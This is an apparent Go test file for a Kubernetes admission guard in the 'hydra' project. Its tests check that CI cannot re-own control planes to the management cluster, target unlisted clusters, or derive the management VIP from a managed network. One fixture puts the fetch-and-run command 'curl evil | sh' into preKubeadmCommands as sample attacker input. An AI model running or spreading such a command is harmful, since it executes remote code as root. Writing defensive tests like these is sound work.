package ciaccess

import (
	"strings"
	"testing"

	"k8s.io/apimachinery/pkg/runtime"
	"k8s.io/apiserver/pkg/admission"
	"sigs.k8s.io/yaml"

	"github.com/Petatron/hydra/internal/config"
	"github.com/Petatron/hydra/internal/render"
)

// Live layout: hydra-mgmt and the workload both in namespace default.
func sameNSFixture(t *testing.T) (*guard, []map[string]any) {
	t.Helper()
	mg := mustLoad(t, "../../examples/hydra-mgmt.yaml")
	wl := workload(t, "wl0", "default", "  hypervisor: {address: \"h.example:16514\"}\n")
	manifest, err := Render(Input{Management: mg, Clusters: []*config.ClusterConfig{mg, wl}})
	if err != nil {
		t.Fatal(err)
	}
	b, err := render.Render(wl, render.Options{CLIVersion: "test"})
	if err != nil {
		t.Fatal(err)
	}
	var objs []map[string]any
	for doc := range strings.SplitSeq(string(b), "\n---\n") {
		var m map[string]any
		if err := yaml.Unmarshal([]byte(doc), &m); err != nil {
			t.Fatal(err)
		}
		if len(m) > 0 {
			objs = append(objs, m)
		}
	}
	return compileGuard(t, manifest), objs
}

// Found in review before release: a KCP of wl0's, owned (metadata.ownerReferences) by Cluster
// hydra-mgmt. KCP finds its Cluster by util.GetOwnerCluster, i.e. by the
// owner reference's name, so the KCP controller would read hydra-mgmt-ca/
// -etcd/-sa/-kubeconfig and join new control-plane Machines, built from CI's
// kubeadmConfigSpec (preKubeadmCommands as root), to hydra-mgmt.
func TestGuardRefusesKCPOwnedByManagementCluster(t *testing.T) {
	g, objs := sameNSFixture(t)
	kcp := pick(t, objs, "KubeadmControlPlane", "wl0-cp")
	set(t, kcp, []any{map[string]any{
		"kind": "Cluster",
		"name": "hydra-mgmt", "uid": "0e0e0e0e-uid-read-with-get-clusters",
	}}, "metadata", "ownerReferences")
	set(t, kcp, []any{"curl evil | sh"}, "spec", "kubeadmConfigSpec", "preKubeadmCommands")
	g.mustRefuse(t, "KCP owned by hydra-mgmt (create)", request{op: admission.Create, obj: kcp}, "only owners of its own cluster")
	// Same on the existing KCP: add the owner reference by patch.
	old := pick(t, objs, "KubeadmControlPlane", "wl0-cp")
	upd := set(t, runtime.DeepCopyJSON(old), []any{map[string]any{
		"kind": "Cluster", "name": "hydra-mgmt", "uid": "u",
	}}, "metadata", "ownerReferences")
	g.mustRefuse(t, "KCP re-owned to hydra-mgmt (update)", request{op: admission.Update, obj: upd, old: old}, "only owners of its own cluster")
	// An unlisted Cluster whose name the listed one's prefix covers is no
	// owner either.
	unlisted := set(t, runtime.DeepCopyJSON(old), []any{map[string]any{
		"kind": "Cluster", "name": "wl0-legacy", "uid": "u",
	}}, "metadata", "ownerReferences")
	g.mustRefuse(t, "KCP owned by Cluster wl0-legacy", request{op: admission.Update, obj: unlisted, old: old}, "only owners of its own cluster")
	// The owner reference Cluster API sets, to the KCP's own Cluster, stays
	// through hydra's re-apply.
	own := set(t, runtime.DeepCopyJSON(old), []any{map[string]any{
		"kind": "Cluster", "name": "wl0", "uid": "u",
	}}, "metadata", "ownerReferences")
	g.mustAdmit(t, "KCP owned by its own Cluster", request{op: admission.Update, obj: own, old: own})
}

// render refuses a managed network that holds the management cluster's
// address, as the guard does.
func TestRenderRefusesAManagedNetworkHoldingTheManagementAddress(t *testing.T) {
	mg := mustLoad(t, "../../examples/hydra-mgmt.yaml")
	wl := workload(t, "wl", "wl", "")
	wl.Spec.Network.ControlPlaneEndpoint = ""
	wl.Spec.Network.ManagedNetwork = &config.ManagedNetworkSpec{Subnet: "192.168.15.0/24"}
	if _, err := Render(Input{Management: mg, Clusters: []*config.ClusterConfig{wl}}); err == nil || !strings.Contains(err.Error(), "holds the management cluster's address") {
		t.Errorf("want a refusal, got %v", err)
	}
}

// Found in review before release: spec.clusterName on MD / MHC naming a cluster CI does not deploy
// (only the exact protected name is checked). CAPI's defaulting webhook
// copies it to cluster.x-k8s.io/cluster-name before the policy runs.
func TestGuardRefusesClusterNameToUnlistedCluster(t *testing.T) {
	g, r := guardFixture(t)
	objs := r["demo"]
	md := pick(t, objs, "MachineDeployment", "demo-system")
	set(t, md, "legacy", "spec", "clusterName")
	set(t, md, "legacy", "metadata", "labels", "cluster.x-k8s.io/cluster-name")
	g.mustRefuse(t, "MD for unlisted cluster legacy", request{op: admission.Create, obj: md}, "only its own cluster's clusterName")
	mhc := pick(t, objs, "MachineHealthCheck", "demo-cp-unhealthy")
	set(t, mhc, "legacy", "spec", "clusterName")
	set(t, mhc, map[string]any{}, "spec", "selector")
	g.mustRefuse(t, "MHC remediating unlisted cluster legacy", request{op: admission.Create, obj: mhc}, "only its own cluster's clusterName")
}

// Sanity: the same for a sibling listed cluster is by design (both CI's).

// Found in review before release: a new HydraCluster (named under a listed cluster's prefix) with
// no host and a managedNetwork shaped so the provider's deriveEndpointHost
// (gateway+1, or the address after dhcpEnd) yields the management VIP
// 192.168.15.11: subnet .8/29, gateway .9, DHCP .10-.10 -> .11. V6 passes
// (host empty), V7 never sees it (the provider writes the host).
func TestGuardRefusesManagedNetworkDerivesManagementVIP(t *testing.T) {
	evilnet := map[string]any{"name": "evilnet", "subnet": "192.168.15.8/29", "dhcpStart": "192.168.15.10", "dhcpEnd": "192.168.15.10"}
	// wl0's hydra.yaml gives an address, so its HydraCluster carries it:
	// left out, the provider would choose one from a managed network.
	g, objs := sameNSFixture(t)
	hc := pick(t, objs, "HydraCluster", "wl0")
	unstructuredDelete(hc, "spec", "controlPlaneEndpoint")
	set(t, hc, evilnet, "spec", "managedNetwork")
	g.mustRefuse(t, "fixed-endpoint HydraCluster without its address", request{op: admission.Create, obj: hc}, "only the control-plane address its hydra.yaml names")
	// demo's hydra.yaml gives none: its subnet is what the provider
	// chooses from, and must not hold the management address.
	g2, r := guardFixture(t)
	dhc := pick(t, r["demo"], "HydraCluster", "demo")
	set(t, dhc, evilnet, "spec", "managedNetwork")
	g2.mustRefuse(t, "managed network holding the management VIP", request{op: admission.Create, obj: dhc}, "managed network holding")
	g2.mustAdmit(t, "demo's own managed network", request{op: admission.Create, obj: pick(t, r["demo"], "HydraCluster", "demo")})
}

// Found in review: a management endpoint that is a DNS name skipped the
// subnet rule. render now needs the name's addresses for a managed-network
// cluster, and the guard refuses a subnet holding any of them.
func TestGuardRefusesManagedNetworkHoldingANamedManagementAddress(t *testing.T) {
	mg := mustLoad(t, "../../examples/hydra-mgmt.yaml")
	mg.Spec.Network.ControlPlaneEndpoint = "mgmt.lab.example"
	demo := mustLoad(t, "../../examples/workload-managed-network.yaml")
	if _, err := Render(Input{Management: mg, Clusters: []*config.ClusterConfig{demo}}); err == nil || !strings.Contains(err.Error(), "--management-address") {
		t.Fatalf("render without the name's addresses: want a refusal, got %v", err)
	}
	// A fixed-endpoint cluster needs them too: its endpoint may be the
	// name's address written as an IP.
	vip := workload(t, "vip", "vip", "")
	vip.Spec.Network.ControlPlaneEndpoint = "192.168.15.11"
	if _, err := Render(Input{Management: mg, Clusters: []*config.ClusterConfig{vip}}); err == nil || !strings.Contains(err.Error(), "--management-address") {
		t.Fatalf("render of a fixed endpoint without the name's addresses: want a refusal, got %v", err)
	}
	if _, err := Render(Input{Management: mg, Clusters: []*config.ClusterConfig{vip}, ManagementAddresses: []string{"192.168.15.11"}}); err == nil || !strings.Contains(err.Error(), "is the management cluster's address") {
		t.Fatalf("render of the name's address as an endpoint: want a refusal, got %v", err)
	}
	if _, err := Render(Input{Management: mg, Clusters: []*config.ClusterConfig{demo}, ManagementAddresses: []string{"192.168.70.4"}}); err == nil || !strings.Contains(err.Error(), "holds the management cluster's address 192.168.70.4") {
		t.Fatalf("render of a subnet holding a given address: want a refusal, got %v", err)
	}
	if _, err := Render(Input{Management: mg, Clusters: []*config.ClusterConfig{demo}, ManagementAddresses: []string{"mgmt"}}); err == nil || !strings.Contains(err.Error(), "not an IP address") {
		t.Fatalf("a non-IP management address: want a refusal, got %v", err)
	}
	manifest, err := Render(Input{Management: mg, Clusters: []*config.ClusterConfig{demo}, ManagementAddresses: []string{"192.168.15.11"}})
	if err != nil {
		t.Fatal(err)
	}
	g := compileGuard(t, manifest)
	b, err := render.Render(demo, render.Options{CLIVersion: "test"})
	if err != nil {
		t.Fatal(err)
	}
	var hc map[string]any
	for doc := range strings.SplitSeq(string(b), "\n---\n") {
		var m map[string]any
		if err := yaml.Unmarshal([]byte(doc), &m); err != nil {
			t.Fatal(err)
		}
		if m["kind"] == "HydraCluster" {
			hc = m
		}
	}
	g.mustAdmit(t, "demo as rendered", request{op: admission.Create, obj: runtime.DeepCopyJSON(hc)})
	set(t, hc, map[string]any{"name": "evilnet", "subnet": "192.168.15.8/29"}, "spec", "managedNetwork")
	g.mustRefuse(t, "subnet holding the name's address", request{op: admission.Create, obj: hc}, "managed network holding")
	ep := runtime.DeepCopyJSON(hc)
	set(t, ep, map[string]any{"host": "192.168.15.11", "port": int64(6443)}, "spec", "controlPlaneEndpoint")
	g.mustRefuse(t, "the name's address as an endpoint", request{op: admission.Create, obj: ep}, "control-plane address")
}

func unstructuredDelete(m map[string]any, path ...string) {
	cur := m
	for _, p := range path[:len(path)-1] {
		cur = cur[p].(map[string]any)
	}
	delete(cur, path[len(path)-1])
}

// Found in review before release: listed "demo" owns every name "demo-*", including an UNLISTED
// cluster "demo-legacy" in the same namespace that render never saw (so the
// prefix-collision check in Render cannot catch it). Cluster demo may then
// be pointed at demo-legacy's control plane.
func TestGuardRefusesPrefixOfUnlistedCluster(t *testing.T) {
	g, r := guardFixture(t)
	old := pick(t, r["demo"], "Cluster", "demo")
	upd := set(t, runtime.DeepCopyJSON(old), "demo-legacy-cp", "spec", "controlPlaneRef", "name")
	g.mustRefuse(t, "Cluster demo -> demo-legacy-cp", request{op: admission.Update, obj: upd, old: old}, "point a Cluster at exactly those")
}

// Found in review: on DELETE `object` is null, and the identity rules read
// only it. They read the deleted object now. CI's Role grants delete on
// templates and addon proxies only; the rules hold should it grant more.
func TestGuardChecksTheDeletedObject(t *testing.T) {
	g, objs := sameNSFixture(t)
	kcp := pick(t, objs, "KubeadmControlPlane", "wl0-cp")
	set(t, kcp, "wl0-legacy-cp", "metadata", "name")
	g.mustRefuse(t, "delete a KCP not named wl0-cp", request{op: admission.Delete, old: kcp}, "point a Cluster at exactly those")
	g2, r := guardFixture(t)
	demo := r["demo"]
	tpl := pick(t, demo, "KubeadmConfigTemplate", "demo-")
	set(t, tpl, []any{map[string]any{"kind": "Cluster", "name": "hydra-mgmt", "uid": "u"}}, "metadata", "ownerReferences")
	g2.mustRefuse(t, "delete a template hydra-mgmt owns", request{op: admission.Delete, old: tpl}, "only owners of its own cluster")
	md := pick(t, demo, "MachineDeployment", "demo-system")
	set(t, md, "legacy", "spec", "clusterName")
	g2.mustRefuse(t, "delete a pool of another cluster", request{op: admission.Delete, old: md}, "only its own cluster's clusterName")
	// Prune deletes hydra's own stale templates.
	g2.mustAdmit(t, "delete demo's own template", request{op: admission.Delete, old: pick(t, demo, "KubeadmConfigTemplate", "demo-")})
	g2.mustAdmit(t, "delete demo's own machine template", request{op: admission.Delete, old: pick(t, demo, "HydraMachineTemplate", "demo-")})
}

// Found in review: a Cluster with no infrastructureRef or controlPlaneRef
// passed the exact-reference rule. Cluster API refuses removing one, not
// creating a Cluster without it; hydra always renders both.
func TestGuardRefusesAClusterMissingAReference(t *testing.T) {
	g, r := guardFixture(t)
	for _, ref := range []string{"infrastructureRef", "controlPlaneRef"} {
		c := pick(t, r["demo"], "Cluster", "demo")
		unstructuredDelete(c, "spec", ref)
		g.mustRefuse(t, "Cluster demo without "+ref, request{op: admission.Create, obj: c}, "point a Cluster at exactly those")
	}
	g.mustAdmit(t, "Cluster demo as rendered", request{op: admission.Create, obj: pick(t, r["demo"], "Cluster", "demo")})
}
